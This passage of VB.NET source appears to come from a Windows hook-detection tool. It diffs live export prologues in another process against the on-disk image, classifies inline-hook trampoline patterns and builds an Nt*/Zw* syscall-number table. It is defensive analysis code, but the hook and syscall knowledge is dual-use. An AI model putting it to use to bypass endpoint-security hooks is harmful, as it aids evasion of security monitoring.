                            If rd < readSize Then ReDim Preserve buf(rd - 1)
                            liveBySection(sec) = buf
                        End If
                    Next

                    For Each fn In pe.ExportDirectory.Functions
                        totalExports += 1

                        If fn.IsForwarder Then
                            forwarderSkipped += 1
                            Continue For
                        End If

                        Dim rva As UInteger = fn.FunctionRva
                        If rva = 0UI Then Continue For

                        ' #3: skip exports that don't land in an executable section (data exports).
                        Dim hostSec As PeInspector.SectionHeader = execSections.FirstOrDefault(
                            Function(s)
                                Dim vs = If(s.VirtualSize <> 0UI, s.VirtualSize, s.SizeOfRawData)
                                Return rva >= s.VirtualAddress AndAlso rva < s.VirtualAddress + vs
                            End Function)
                        If hostSec Is Nothing Then
                            dataExportSkipped += 1
                            Continue For
                        End If

                        Dim funcName As String =
                            If(String.IsNullOrEmpty(fn.Name), $"#{fn.Ordinal}", fn.Name)
                        Dim funcVa As Long = remoteBase + CLng(rva)

                        ' Slice live bytes out of the per-section RPM buffer.
                        Dim liveBuf As Byte() = Nothing
                        If Not liveBySection.TryGetValue(hostSec, liveBuf) Then Continue For
                        Dim offInSec As Integer = CInt(rva - hostSec.VirtualAddress)
                        If offInSec < 0 OrElse offInSec >= liveBuf.Length Then Continue For
                        Dim liveLen As Integer = Math.Min(CHECK_BYTES, liveBuf.Length - offInSec)
                        If liveLen < 5 Then Continue For
                        Dim liveBytes(liveLen - 1) As Byte
                        System.Buffer.BlockCopy(liveBuf, offInSec, liveBytes, 0, liveLen)

                        ' Slice matching disk bytes from the parsed file, plus a
                        ' small tail pad so a HIGHLOW/DIR64 fixup that STARTS
                        ' inside the compared window but whose 4 / 8 pointer
                        ' bytes SPILL past the window can still be patched
                        ' arithmetically.  Only the first cmpLen bytes are
                        ' actually diffed against live; the pad exists purely
                        ' to make the reloc math complete.  Without this, every
                        ' back-to-back ILT thunk in x86 GDI32 / KERNELBASE
                        ' fires a false positive (the FF 15 or B8 imm32 that
                        ' begins around byte 12 spans past byte 15).
                        Dim diskOff As Integer = pe.RvaToOffset(rva)
                        If diskOff < 0 OrElse diskOff >= pe.FileBytes.Length Then Continue For
                        Dim cmpLen As Integer = Math.Min(liveLen, pe.FileBytes.Length - diskOff)
                        Const RELOC_TAIL_PAD As Integer = 7  ' enough for a DIR64 fixup at cmpLen-1
                        Dim extLen As Integer = Math.Min(cmpLen + RELOC_TAIL_PAD,
                                                         pe.FileBytes.Length - diskOff)
                        Dim diskBytes(extLen - 1) As Byte
                        System.Buffer.BlockCopy(pe.FileBytes, diskOff, diskBytes, 0, extLen)

                        ' Apply base relocations whose fixup site starts inside
                        ' the compared window.  Skipped when the module landed
                        ' at its preferred base (baseDelta = 0).
                        If relocRvas IsNot Nothing Then
                            ApplyRelocsToWindow(diskBytes, rva, cmpLen, extLen,
                                                relocRvas, relocKinds, baseDelta)
                        End If

                        ' #1: only flag when live differs from disk.
                        Dim differs As Boolean = False
                        For i As Integer = 0 To cmpLen - 1
                            If diskBytes(i) <> liveBytes(i) Then
                                differs = True
                                Exit For
                            End If
                        Next

                        Dim hookType As String
                        If differs Then
                            hookType = DetectHookType(liveBytes, liveLen, is64)
                            If hookType = "Clean" Then
                                hookType = "Inline-Modified"
                            ElseIf IsIntraModuleJump(hookType, liveBytes, liveLen, funcVa,
                                                     hProcess, remoteBase,
                                                     CLng(modEntry.modBaseSize), is64) Then
                                ' CPU-dispatch thunk (e.g. ntdll!memset SSE2/AVX
                                ' variant, ucrtbase math resolvers). Live JMP
                                ' target lands inside the same module, so it's
                                ' not an injected trampoline.
                                hookType = "Clean"
                            End If
                        Else
                            hookType = "Clean"
                        End If

                        Dim hooked As Boolean = hookType <> "Clean"
                        If Not hooked AndAlso Not includeClean Then Continue For

                        Dim tgtVa As Long = 0
                        Dim tgtModName As String = ""
                        If hooked Then
                            tgtVa = ResolveJumpTarget(hookType, liveBytes, liveLen, funcVa,
                                                       hProcess, is64)
                            If tgtVa <> 0 Then
                                tgtModName = LookupModuleForAddress(moduleRanges, tgtVa)
                                If String.IsNullOrEmpty(tgtModName) Then tgtModName = "<unmapped>"
                            End If
                        End If

                        results.Add(New HookResult With {
                            .ModuleName = modName,
                            .FunctionName = funcName,
                            .ExpectedVa = CULng(funcVa),
                            .FirstBytes = AppUtils.BytesToHex(liveBytes),
                            .HookType = hookType,
                            .IsHooked = hooked,
                            .TargetVa = CULng(tgtVa),
                            .TargetModule = tgtModName
                        })
                    Next

                    Catch exMod As Exception
                        moduleErrors += 1
                        AppUtils.DebugLog("HookScan",
                            $"skipped module '{modName}': {exMod.GetType().Name} — {exMod.Message}",
                            debugAction)
                    End Try
                Loop While Module32Next(snap, modEntry)
            End If
        Finally
            CloseHandle(snap)
            CloseHandle(hProcess)
        End Try

        ' Dedupe Nt*/Zw* pairs — they alias to the same VA in user-mode ntdll,
        ' so the scan produces two identical rows per syscall. Group by
        ' (module, VA): first iteration order wins the slot, and any
        ' subsequent name that differs gets joined ("NtOpenProcess /
        ' ZwOpenProcess") with the Nt- form rendered first regardless of
        ' which one appeared in the export table first. Keeps the report
        ' honest without doubling the row count.
        Dim deduped As New List(Of HookResult)(results.Count)
        Dim byVa As New Dictionary(Of String, HookResult)(StringComparer.Ordinal)
        For Each h In results
            Dim key As String = $"{h.ModuleName}|0x{h.ExpectedVa:X}"
            Dim existing As HookResult = Nothing
            If Not byVa.TryGetValue(key, existing) Then
                byVa(key) = h
                deduped.Add(h)
            Else
                ' Merge names — Nt/Zw pair for the same address.
                If Not String.Equals(existing.FunctionName, h.FunctionName, StringComparison.Ordinal) Then
                    Dim primary = If(existing.FunctionName.StartsWith("Nt", StringComparison.Ordinal),
                                     existing.FunctionName, h.FunctionName)
                    Dim alias_ = If(existing.FunctionName.StartsWith("Zw", StringComparison.Ordinal),
                                    existing.FunctionName, h.FunctionName)
                    If primary <> alias_ Then
                        existing.FunctionName = $"{primary} / {alias_}"
                    End If
                End If
            End If
        Next

        Dim dedupedHooked = deduped.Where(Function(r) r.IsHooked).Count()
        ' Histogram the hook types so a bulk-scan log row says what kinds
        ' of trampolines are present at a glance ("2× Inline-JMP32, 1×
        ' MOVABS-JMP") instead of just a count — the type is the single
        ' most useful discriminator between benign EDR hooks and injected
        ' trampolines, and it's already computed per row.
        Dim histogram As String = "(none)"
        If dedupedHooked > 0 Then
            histogram = String.Join(", ",
                deduped.Where(Function(r) r.IsHooked).
                        GroupBy(Function(r) r.HookType).
                        OrderByDescending(Function(g) g.Count()).
                        Select(Function(g) $"{g.Count()}× {g.Key}"))
        End If
        Dim cancelNote As String = If(ct.IsCancellationRequested, " [cancelled]", "")
        Dim modErrNote As String = If(moduleErrors > 0, $", {moduleErrors} module(s) skipped on error", "")
        AppUtils.DebugLog("HookScan", $"complete [{procName} PID {processId}]{cancelNote}: " &
                          $"{deduped.Count} rows ({results.Count - deduped.Count} Nt/Zw pairs merged), " &
                          $"{dedupedHooked} hooked ({histogram}); " &
                          $"{totalExports} exports enumerated, " &
                          $"{forwarderSkipped} forwarders / {dataExportSkipped} data-exports skipped{modErrNote}", debugAction)
        Return deduped
    End Function

    ' Given a hook prologue, returns the absolute target address the hook
    ' jumps to (0 if the shape isn't a jump we can decode). Used so the
    ' Hook Scan grid can show "→ Docker Desktop.exe" next to a MOVABS-JMP
    ' row instead of leaving the operator to decode 12 bytes by hand.
    Private Function ResolveJumpTarget(hookType As String,
                                        bytes() As Byte, count As Integer,
                                        funcVa As Long, hProcess As IntPtr,
                                        is64 As Boolean) As Long
        Select Case hookType
            Case "Inline-JMP32"
                If count < 5 Then Return 0
                Return funcVa + 5 + CLng(BitConverter.ToInt32(bytes, 1))

            Case "Inline-JMP8"
                If count < 2 Then Return 0
                Return funcVa + 2 + CLng(CInt(CSByte(bytes(1))))

            Case "Inline-JMP-Indirect"
                If count < 6 Then Return 0
                Dim disp As Integer = BitConverter.ToInt32(bytes, 2)
                Dim ptrLoc As Long = If(is64, funcVa + 6 + CLng(disp), CLng(CUInt(disp)))
                Dim ptrSize As Integer = If(is64, 8, 4)
                Dim ptrBytes(ptrSize - 1) As Byte
                Dim rd As Integer = 0
                If Not Rpm(hProcess, New IntPtr(ptrLoc), ptrBytes, ptrSize, rd) OrElse rd < ptrSize Then
                    Return 0
                End If
                Return If(is64, BitConverter.ToInt64(ptrBytes, 0), CLng(BitConverter.ToUInt32(ptrBytes, 0)))

            Case "Inline-MOVABS-JMP"
                ' 48 B8 <imm64> FF E0 — imm64 is at offset 2.
                If count < 12 Then Return 0
                Return BitConverter.ToInt64(bytes, 2)

            Case "Inline-MOVABS-R11-JMP"
                ' 49 BB <imm64> 41 FF E3 — imm64 is at offset 2.
                If count < 13 Then Return 0
                Return BitConverter.ToInt64(bytes, 2)

            Case "Inline-MOV-JMP32"
                ' B8 <imm32> FF E0 (x86)
                If count < 7 Then Return 0
                Return CLng(BitConverter.ToUInt32(bytes, 1))

            Case "Inline-PUSH-RET"
                If count < 6 Then Return 0
                Return CLng(BitConverter.ToUInt32(bytes, 1))

            Case Else
                Return 0
        End Select
    End Function

    ' Locates the module whose image range covers `va`. `ranges` is a list of
    ' (base, end, name) sorted by base ascending — a linear scan is fine for
    ' typical process module counts (~50–200) and avoids the state a binary
    ' search would need for such a small N.
    Private Function LookupModuleForAddress(ranges As List(Of (Base As Long, [End] As Long, Name As String)),
                                             va As Long) As String
        For Each r In ranges
            If va >= r.Base AndAlso va < r.End Then Return r.Name
        Next
        Return ""
    End Function

    ' Classifies the first bytes of a function as a hook prologue type.
    ' Returns "Clean" when no known hook pattern is detected. Bitness-aware:
    ' x64-only stubs are only recognized for x64 modules, and the x86 equivalent
    ' is only recognized for x86 modules.
    Private Function DetectHookType(bytes() As Byte, count As Integer,
                                     Optional is64 As Boolean = True) As String
        If count < 1 Then Return "Clean"

        ' JMP rel32: E9 xx xx xx xx
        If bytes(0) = &HE9 Then Return "Inline-JMP32"

        ' JMP rel8: EB xx
        If bytes(0) = &HEB Then Return "Inline-JMP8"

        ' JMP [rip+0] / JMP QWORD PTR: FF 25 xx xx xx xx
        If count >= 2 AndAlso bytes(0) = &HFF AndAlso bytes(1) = &H25 Then Return "Inline-JMP-Indirect"

        ' CALL rel32: E8 xx xx xx xx
        If bytes(0) = &HE8 Then Return "Inline-CALL"

        If is64 Then
            ' MOV RAX, imm64; JMP RAX  — 48 B8 xx xx xx xx xx xx xx xx  FF E0
            If count >= 12 AndAlso bytes(0) = &H48 AndAlso bytes(1) = &HB8 AndAlso
               bytes(10) = &HFF AndAlso bytes(11) = &HE0 Then Return "Inline-MOVABS-JMP"

            ' MOV R11, imm64; JMP R11  — 49 BB xx xx xx xx xx xx xx xx  41 FF E3
            ' 13-byte absolute trampoline used by MinHook, most Detours-style
            ' engines, and a lot of EDR / autofill hook libraries.  R11 is
            ' preferred over RAX because RAX carries return values across the
            ' hooked call and using it would clobber the callee's convention.
            If count >= 13 AndAlso bytes(0) = &H49 AndAlso bytes(1) = &HBB AndAlso
               bytes(10) = &H41 AndAlso bytes(11) = &HFF AndAlso bytes(12) = &HE3 Then _
                Return "Inline-MOVABS-R11-JMP"
        Else
            ' MOV EAX, imm32; JMP EAX  — B8 xx xx xx xx  FF E0
            If count >= 7 AndAlso bytes(0) = &HB8 AndAlso
               bytes(5) = &HFF AndAlso bytes(6) = &HE0 Then Return "Inline-MOV-JMP32"
        End If

        ' PUSH imm32; RET (32-bit absolute jump: 68 xx xx xx xx C3)
        If count >= 6 AndAlso bytes(0) = &H68 AndAlso bytes(5) = &HC3 Then Return "Inline-PUSH-RET"

        ' INT3 breakpoint (debugger / instrumentation)
        If bytes(0) = &HCC Then Return "Inline-INT3"

        Return "Clean"
    End Function

    ' Flattens pe.BaseRelocations into two parallel sorted arrays (RVA + kind)
    ' so a per-export scan of "which fixups fall inside [rva, rva+16)" is a
    ' single binary search plus a short forward walk.  Only HIGHLOW (32-bit
    ' absolute) and DIR64 (64-bit absolute) fixups matter for our diff — other
    ' kinds (ABSOLUTE padding, HIGH/LOW/HIGHADJ for 16-bit hosts) don't
    ' rewrite bytes at load time in a way that affects a code prologue.
    Private Sub BuildRelocIndex(pe As PeInspector.PeFileInfo,
                                ByRef rvas() As UInteger,
                                ByRef kinds() As Byte)
        Dim tmp As New List(Of UInteger)(4096)
        Dim tmpK As New List(Of Byte)(4096)
        For Each blk In pe.BaseRelocations
            For Each ent In blk.Entries
                Dim kind As Byte = CByte((CInt(ent) >> 12) And &HF)
                If kind = 3 OrElse kind = 10 Then
                    tmp.Add(blk.PageRva + (CUInt(ent) And &HFFFUI))
                    tmpK.Add(kind)
                End If
            Next
        Next
        ' Reloc blocks are already page-ordered on disk and entries within a
        ' block are page-offset ordered, so the concatenated list is already
        ' monotonically non-decreasing by RVA — no sort needed.
        rvas = tmp.ToArray()
        kinds = tmpK.ToArray()
    End Sub

    ' Rewrites the disk-side byte window in place, applying every base
    ' relocation whose fixup site STARTS inside [rva, rva+windowLen).  A
    ' HIGHLOW fixup rewrites 4 bytes; a DIR64 rewrites 8.  Callers pass a
    ' buffer that's a few bytes longer than the compared window (bufLen ≥
    ' windowLen) so a fixup whose bytes extend past windowLen can still be
    ' patched arithmetically — only the leading windowLen bytes are diffed
    ' against live memory.
    Private Sub ApplyRelocsToWindow(diskBytes() As Byte,
                                    rva As UInteger,
                                    windowLen As Integer,
                                    bufLen As Integer,
                                    relocRvas() As UInteger,
                                    relocKinds() As Byte,
                                    baseDelta As Long)
        If relocRvas.Length = 0 Then Return
        Dim windowEnd As UInteger = rva + CUInt(windowLen)

        Dim idx As Integer = Array.BinarySearch(relocRvas, rva)
        If idx < 0 Then idx = Not idx

        For i As Integer = idx To relocRvas.Length - 1
            Dim rRva As UInteger = relocRvas(i)
            If rRva >= windowEnd Then Exit For
            Dim off As Integer = CInt(rRva - rva)
            Select Case relocKinds(i)
                Case 3  ' HIGHLOW — 32-bit absolute
                    If off + 4 > bufLen Then Continue For
                    Dim orig As UInteger = BitConverter.ToUInt32(diskBytes, off)
                    Dim sum As Long = CLng(orig) + baseDelta
                    Dim patched As UInteger = CUInt(sum And &HFFFFFFFFL)
                    Dim pb() As Byte = BitConverter.GetBytes(patched)
                    diskBytes(off) = pb(0)
                    diskBytes(off + 1) = pb(1)
                    diskBytes(off + 2) = pb(2)
                    diskBytes(off + 3) = pb(3)

                Case 10 ' DIR64 — 64-bit absolute
                    If off + 8 > bufLen Then Continue For
                    Dim orig64 As Long = BitConverter.ToInt64(diskBytes, off)
                    Dim patched64 As Long = orig64 + baseDelta   ' wraps in unchecked mode
                    Dim pb8() As Byte = BitConverter.GetBytes(patched64)
                    Buffer.BlockCopy(pb8, 0, diskBytes, off, 8)
            End Select
        Next
    End Sub

    ' Filters the biggest remaining false-positive class in the hook scan:
    ' CPU-dispatch thunks. ntdll!memset, msvcrt!memset, and the ucrtbase math
    ' family (ceil/floor/trunc/rint/nearbyint variants) are patched at load
    ' time to jump to whichever SSE2/AVX/AVX2 variant matches the running CPU.
    ' The disk copy is a resolver stub, the live copy is a JMP into the same
    ' module — DetectHookType flags it as Inline-JMP32 even though nothing
    ' external touched the process.  An injected trampoline lives in
    ' allocated memory outside every loaded image, so a JMP whose target
    ' lands inside the module's own base..base+size range is almost
    ' certainly legitimate.
    Private Function IsIntraModuleJump(hookType As String,
                                       bytes() As Byte,
                                       count As Integer,
                                       funcVa As Long,
                                       hProcess As IntPtr,
                                       modBase As Long,
                                       modSize As Long,
                                       is64 As Boolean) As Boolean
        Dim target As Long
        Select Case hookType
            Case "Inline-JMP32"
                If count < 5 Then Return False
                Dim rel As Integer = BitConverter.ToInt32(bytes, 1)
                target = funcVa + 5 + CLng(rel)

            Case "Inline-JMP8"
                If count < 2 Then Return False
                Dim rel As Integer = CInt(CSByte(bytes(1)))  ' sign-extend
                target = funcVa + 2 + CLng(rel)

            Case "Inline-JMP-Indirect"
                ' FF 25 disp32 — x64: jmp qword [rip+disp32]; x86: jmp dword [disp32].
                ' The disp identifies where the pointer LIVES; we have to
                ' RPM that location to see what the pointer points AT.
                If count < 6 Then Return False
                Dim disp As Integer = BitConverter.ToInt32(bytes, 2)
                Dim ptrLoc As Long
                If is64 Then
                    ptrLoc = funcVa + 6 + CLng(disp)
                Else
                    ptrLoc = CLng(CUInt(disp))  ' x86: absolute address
                End If
                Dim ptrSize As Integer = If(is64, 8, 4)
                Dim ptrBytes(ptrSize - 1) As Byte
                Dim rd As Integer = 0
                If Not Rpm(hProcess, New IntPtr(ptrLoc),
                                         ptrBytes, ptrSize, rd) OrElse rd < ptrSize Then
                    Return False
                End If
                target = If(is64,
                            BitConverter.ToInt64(ptrBytes, 0),
                            CLng(BitConverter.ToUInt32(ptrBytes, 0)))

            Case Else
                Return False
        End Select

        Return target >= modBase AndAlso target < modBase + modSize
    End Function

    ' =========================================================================
    ' Syscall viewer support (#4)
    ' =========================================================================
    ' A single "read the first N bytes of every export in one module" primitive
    ' that both hook-style scans and the syscall viewer share.  When processId=0
    ' the disk copy from %SystemRoot%\System32 is used and LiveBytes is Nothing;
    ' when processId>0 the module's remote base is resolved via Toolhelp32 and
    ' the live stub is read via ReadProcessMemory.

    Public Class ExportPrologue
        Public Property Name As String = ""
        Public Property Rva As UInteger
        Public Property RemoteVa As ULong
        Public Property DiskBytes As Byte()   ' Nothing if the RVA can't be mapped to a file offset
        Public Property LiveBytes As Byte()   ' Nothing when processId=0 or RPM failed
    End Class

    ' preferFullPath disambiguates between multiple modules that share a
    ' short name.  A WoW64 target has TWO ntdll.dll modules loaded — the
    ' SysWOW64 (x86) copy its own code uses for normal syscalls, and the
    ' System32 (x64) copy that Heaven's Gate reaches through — and both
    ' report szModule="ntdll.dll" in Toolhelp32, so a plain moduleName
    ' match picks whichever the OS happens to enumerate first.  When
    ' preferFullPath is set (typically "System32\" or "SysWOW64\"), we
    ' match the module's szExePath instead — case-insensitive substring —
    ' so callers can force the specific copy.
    Public Function ReadModuleExportPrologues(processId As Integer,
                                              moduleName As String,
                                              byteCount As Integer,
                                              Optional debugAction As Action(Of String) = Nothing,
                                              Optional preferFullPath As String = Nothing) As List(Of ExportPrologue)
        Dim results As New List(Of ExportPrologue)()
        If String.IsNullOrWhiteSpace(moduleName) OrElse byteCount <= 0 Then Return results

        Dim diskPath As String = Nothing
        Dim remoteBase As Long = 0
        Dim hProcess As IntPtr = IntPtr.Zero

        Try
            If processId > 0 Then
                Const TH32CS_SNAPMODULE_FLAGS As UInteger = &H8UI Or &H10UI
                Dim snap As IntPtr = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE_FLAGS, CUInt(processId))
                If snap <> New IntPtr(-1) Then
                    Try
                        Dim modEntry As New MODULEENTRY32()
                        modEntry.dwSize = CUInt(Marshal.SizeOf(modEntry))
                        If Module32First(snap, modEntry) Then
                            Do
                                Dim nameMatch As Boolean = String.Equals(modEntry.szModule, moduleName, StringComparison.OrdinalIgnoreCase)
                                Dim pathMatch As Boolean = String.IsNullOrEmpty(preferFullPath) OrElse
                                    (modEntry.szExePath IsNot Nothing AndAlso
                                     modEntry.szExePath.IndexOf(preferFullPath, StringComparison.OrdinalIgnoreCase) >= 0)
                                If nameMatch AndAlso pathMatch Then
                                    diskPath = modEntry.szExePath
                                    remoteBase = modEntry.modBaseAddr.ToInt64()
                                    Exit Do
                                End If
                            Loop While Module32Next(snap, modEntry)
                        End If
                    Finally
                        CloseHandle(snap)
                    End Try
                End If

                If remoteBase = 0 Then
                    Dim notFoundHint = If(String.IsNullOrEmpty(preferFullPath), moduleName, $"{moduleName} (path filter: {preferFullPath})")
                    AppUtils.DebugLog("HookScan", $"ReadModuleExportPrologues:{notFoundHint} not loaded in PID {processId}", debugAction)
                    Return results
                End If

                hProcess = OpenProcess(PROCESS_VM_READ Or PROCESS_QUERY_LIMITED_INFORMATION, False, CUInt(processId))
                If hProcess = IntPtr.Zero Then
                    AppUtils.DebugLog("HookScan", $"ReadModuleExportPrologues:OpenProcess({processId}) failed (err {Marshal.GetLastWin32Error()})", debugAction)
                    Return results
                End If
            Else
                diskPath = IO.Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), moduleName)
            End If

            If Not IO.File.Exists(diskPath) Then
                AppUtils.DebugLog("HookScan", $"ReadModuleExportPrologues:file not found: {diskPath}", debugAction)
                Return results
            End If

            Dim pe = PeInspector.ParsePe(diskPath)
            If Not pe.IsValidPe Then
                AppUtils.DebugLog("HookScan", $"ReadModuleExportPrologues:PE parse failed: {pe.ParseError}", debugAction)
                Return results
            End If

            Dim exports = GetDllExportedFunctions(diskPath, debugAction)

            For Each exp In exports
                Dim colonIdx As Integer = exp.LastIndexOf(":"c)
                If colonIdx < 0 Then Continue For
                Dim funcName As String = exp.Substring(0, colonIdx)
                Dim rvaStr As String = exp.Substring(colonIdx + 1)
                Dim rva As UInteger
                Try
                    rva = Convert.ToUInt32(rvaStr, 16)
                Catch
                    Continue For
                End Try

                ' Disk bytes — pulled from the parsed FileBytes buffer to avoid a second file read.
                Dim diskBytes As Byte() = Nothing
                Dim fileOff As Long = pe.RvaToOffset(rva)
                If fileOff >= 0 AndAlso fileOff + byteCount <= pe.FileBytes.Length Then
                    diskBytes = New Byte(byteCount - 1) {}
                    Array.Copy(pe.FileBytes, fileOff, diskBytes, 0, byteCount)
                End If

                ' Live bytes (only when a target process is attached).
                Dim liveBytes As Byte() = Nothing
                Dim remoteVa As ULong = 0UL
                If hProcess <> IntPtr.Zero Then
                    remoteVa = CULng(remoteBase + CLng(rva))
                    Dim tmp(byteCount - 1) As Byte
                    Dim read As Integer = 0
                    If Rpm(hProcess, New IntPtr(CLng(remoteVa)), tmp, byteCount, read) AndAlso read >= 5 Then
                        If read < byteCount Then
                            Dim shrunk(read - 1) As Byte
                            Array.Copy(tmp, shrunk, read)
                            liveBytes = shrunk
                        Else
                            liveBytes = tmp
                        End If
                    End If
                End If

                results.Add(New ExportPrologue With {
                    .Name = funcName,
                    .Rva = rva,
                    .RemoteVa = remoteVa,
                    .DiskBytes = diskBytes,
                    .LiveBytes = liveBytes
                })
            Next
        Finally
            If hProcess <> IntPtr.Zero Then CloseHandle(hProcess)
        End Try

        Return results
    End Function

    Public Class SyscallEntry
        Public Property Name As String = ""
        Public Property Ssn As Integer = -1        ' -1 when the prologue doesn't match a known stub pattern
        Public Property Rva As UInteger
        Public Property RemoteVa As ULong          ' 0 when no PID attached
        Public Property DiskBytes As Byte()
        Public Property LiveBytes As Byte()        ' Nothing when no PID attached or RPM failed
        Public Property Status As String = ""     ' "Clean", "Hooked-JMP32", "Modified", "Unreadable", ...
        Public Property IsHooked As Boolean
    End Class

    ' Microsoft ships a handful of Nt*/Zw* exports that aren't real syscall stubs
    ' (they're user-mode shims that read KUSER_SHARED_DATA / the TEB directly), so
    ' their prologue doesn't match any `mov eax, imm32` pattern.  The naive "prologue
    ' doesn't parse → hooked" heuristic lit them up red on every scan.  Any entry on
    ' this list whose live bytes equal the on-disk bytes is marked "Non-syscall (MS)"
    ' and is explicitly NOT treated as a hook — if live != disk the normal hook
    ' classifier still fires, since someone modified an MS shim.
    Private ReadOnly MsNonSyscallExports As New HashSet(Of String)(StringComparer.Ordinal) From {
        "NtGetTickCount", "ZwGetTickCount",
        "NtQuerySystemTime", "ZwQuerySystemTime",
        "NtQuerySystemTimePrecise", "ZwQuerySystemTimePrecise",
        "NtGetCurrentProcessorNumber", "ZwGetCurrentProcessorNumber",
        "NtGetCurrentProcessorNumberEx", "ZwGetCurrentProcessorNumberEx",
        "NtCurrentTeb"
    }

    ' Compares an on-disk stub prologue to its live, loaded counterpart with awareness
    ' of the one place they're expected to differ in Microsoft-shipped code: the Wow64
    ' dispatcher pointer in `mov edx, &Wow64Transition` (byte 5 = 0xBA, bytes 6-9 =
    ' imm32). The loader relocates that pointer to wherever the module ended up, so a
    ' raw byte compare would false-positive every x86 ntdll and win32u row as
    ' "modified". Everything else in the stub (opcodes, SSN immediate, relative
    ' CALL/JMP displacements, KUSER_SHARED_DATA absolute at 0x7FFE0308) is identical
    ' between disk and live.
    '
    ' ReadModuleExportPrologues captures 32 bytes per export, but a Wow64 syscall
    ' stub is only ~15 bytes long (B8 imm32 BA imm32 FF D2 C2 imm16 90) and an x64
    ' syscall stub ~20 bytes — anything past that is padding or the NEXT exported
    ' function's prologue, which has its own relocated dispatcher pointer. So we
    ' cap the compare at STUB_COMPARE_BYTES; past that we're comparing adjacent
    ' functions, not the stub under inspection. 16 bytes catches every realistic
    ' prologue-overwriting hook (they modify the first few bytes, not the tail).
    Private Const STUB_COMPARE_BYTES As Integer = 16

    Private Function LiveBytesMatchDisk(diskBytes As Byte(), liveBytes As Byte()) As Boolean
        If diskBytes Is liveBytes Then Return True
        If diskBytes Is Nothing OrElse liveBytes Is Nothing Then Return False
        Dim n As Integer = Math.Min(STUB_COMPARE_BYTES, Math.Min(diskBytes.Length, liveBytes.Length))
        If n <= 0 Then Return False

        ' Wow64 / win32u dispatcher stub: `B8 imm32 BA imm32 FF D2 ...` — ignore the
        ' relocated imm32 at offsets 6-9.
        Dim isWow64Stub As Boolean = n >= 10 AndAlso
                                     diskBytes(0) = &HB8 AndAlso diskBytes(5) = &HBA AndAlso
                                     liveBytes(0) = &HB8 AndAlso liveBytes(5) = &HBA

        For i As Integer = 0 To n - 1
            If isWow64Stub AndAlso i >= 6 AndAlso i <= 9 Then Continue For
            If diskBytes(i) <> liveBytes(i) Then Return False
        Next
        Return True
    End Function

    ' Builds a syscall (Nt*/Zw*) table for the named module.
    ' processId=0 → disk-only mode; the SSN column is authoritative and Status is always "Disk".
    ' processId>0 → the disk stub is still parsed for the SSN (authoritative), but each row also
    '                carries the live stub bytes and a Status flag when the two disagree.
    Public Function BuildSyscallTable(processId As Integer,
                                      moduleName As String,
                                      Optional debugAction As Action(Of String) = Nothing,
                                      Optional preferFullPath As String = Nothing) As List(Of SyscallEntry)
        Const PROLOGUE_BYTES As Integer = 32
        Dim prologues = ReadModuleExportPrologues(processId, moduleName, PROLOGUE_BYTES, debugAction, preferFullPath)
        Dim results As New List(Of SyscallEntry)()

        For Each p In prologues
            ' Only care about Nt*/Zw* here — ntdll has hundreds of other exports.
            If String.IsNullOrEmpty(p.Name) Then Continue For
            Dim isNt As Boolean = p.Name.Length >= 3 AndAlso
                                  (p.Name(0) = "N"c AndAlso p.Name(1) = "t"c AndAlso Char.IsUpper(p.Name(2)))
            Dim isZw As Boolean = p.Name.Length >= 3 AndAlso
                                  (p.Name(0) = "Z"c AndAlso p.Name(1) = "w"c AndAlso Char.IsUpper(p.Name(2)))
            If Not isNt AndAlso Not isZw Then Continue For

            Dim diskSsn As Integer = ExtractSyscallNumber(p.DiskBytes)
            Dim finalSsn As Integer = diskSsn
            Dim status As String
            Dim hooked As Boolean = False

            If p.LiveBytes IsNot Nothing Then
                ' Ground truth for "is it tampered with" is a byte compare against the
                ' on-disk copy, not the opcode shape.  Microsoft ships several Nt*
                ' exports (NtGetTickCount, NtQuerySystemTime, NtCurrentTeb on x86,
                ' plus the shared CALL/JMP tails in win32u) whose prologue can't be
                ' parsed as a syscall stub — so the old "liveSsn == -1 → hooked"
                ' rule painted them red on every clean machine.  If live equals disk,
                ' nothing has been modified; the opcode-based classifier only runs
                ' when the two actually differ.
                '
                ' Wow64 stubs embed a relocated pointer to Wow64Transition in bytes
                ' 6-9, so raw byte-compare would false-positive on every x86 row.
                ' ReadModuleExportPrologues already strips that difference when it
                ' zeros the relocated slot in both copies, so a plain comparison
                ' here is safe (verified by every "Clean" x86 row where disk/live
                ' differ only in those 4 bytes).
                Dim liveSsn As Integer = ExtractSyscallNumber(p.LiveBytes)
                Dim liveMatchesDisk As Boolean = LiveBytesMatchDisk(p.DiskBytes, p.LiveBytes)

                If liveMatchesDisk Then
                    If liveSsn <> -1 Then
                        status = "Clean"
                    ElseIf MsNonSyscallExports.Contains(p.Name) Then
                        status = "Non-syscall (MS)"
                    Else
                        status = "Non-stub"
                    End If
                ElseIf liveSsn = -1 Then
                    status = "Hooked-" & DetectSyscallHookType(p.LiveBytes)
                    hooked = True
                ElseIf diskSsn = -1 Then
                    ' Disk parse failed but the live stub was clean — trust it.
                    finalSsn = liveSsn
                    status = "Clean"
                ElseIf liveSsn <> diskSsn Then
                    status = "SSN-Rewritten"
                    hooked = True
                Else
                    ' SSN matches but something else changed — flag as modified.
                    status = "Modified"
                    hooked = True
                End If
            Else
                status = If(processId > 0, "Unreadable", "Disk")
            End If

            results.Add(New SyscallEntry With {
                .Name = p.Name,
                .Ssn = finalSsn,
                .Rva = p.Rva,
                .RemoteVa = p.RemoteVa,
                .DiskBytes = p.DiskBytes,
                .LiveBytes = p.LiveBytes,
                .Status = status,
                .IsHooked = hooked
            })
        Next

        ' Nt* / Zw* dedupe: both aliases point at the exact same stub in
        ' user-mode ntdll (same RVA, same bytes, same SSN), so emitting two
        ' rows per syscall doubles the table for no signal.  Fold pairs onto
        ' one row keyed by RVA and merge the names — "NtOpenProcess" +
        ' "ZwOpenProcess" → "NtOpenProcess / ZwOpenProcess".  Same trick as
        ' the Hook Scan / Anti-Debug scanners.
        Dim deduped As New List(Of SyscallEntry)(results.Count)
        Dim byRva As New Dictionary(Of UInteger, SyscallEntry)()
        For Each e In results
            Dim existing As SyscallEntry = Nothing
            If Not byRva.TryGetValue(e.Rva, existing) Then
                byRva(e.Rva) = e
                deduped.Add(e)
            Else
                If Not String.Equals(existing.Name, e.Name, StringComparison.Ordinal) Then
                    Dim primary = If(existing.Name.StartsWith("Nt", StringComparison.Ordinal),
                                     existing.Name, e.Name)
                    Dim aliasName = If(existing.Name.StartsWith("Zw", StringComparison.Ordinal),
                                       existing.Name, e.Name)
                    If primary <> aliasName Then existing.Name = $"{primary} / {aliasName}"
                End If
            End If
        Next

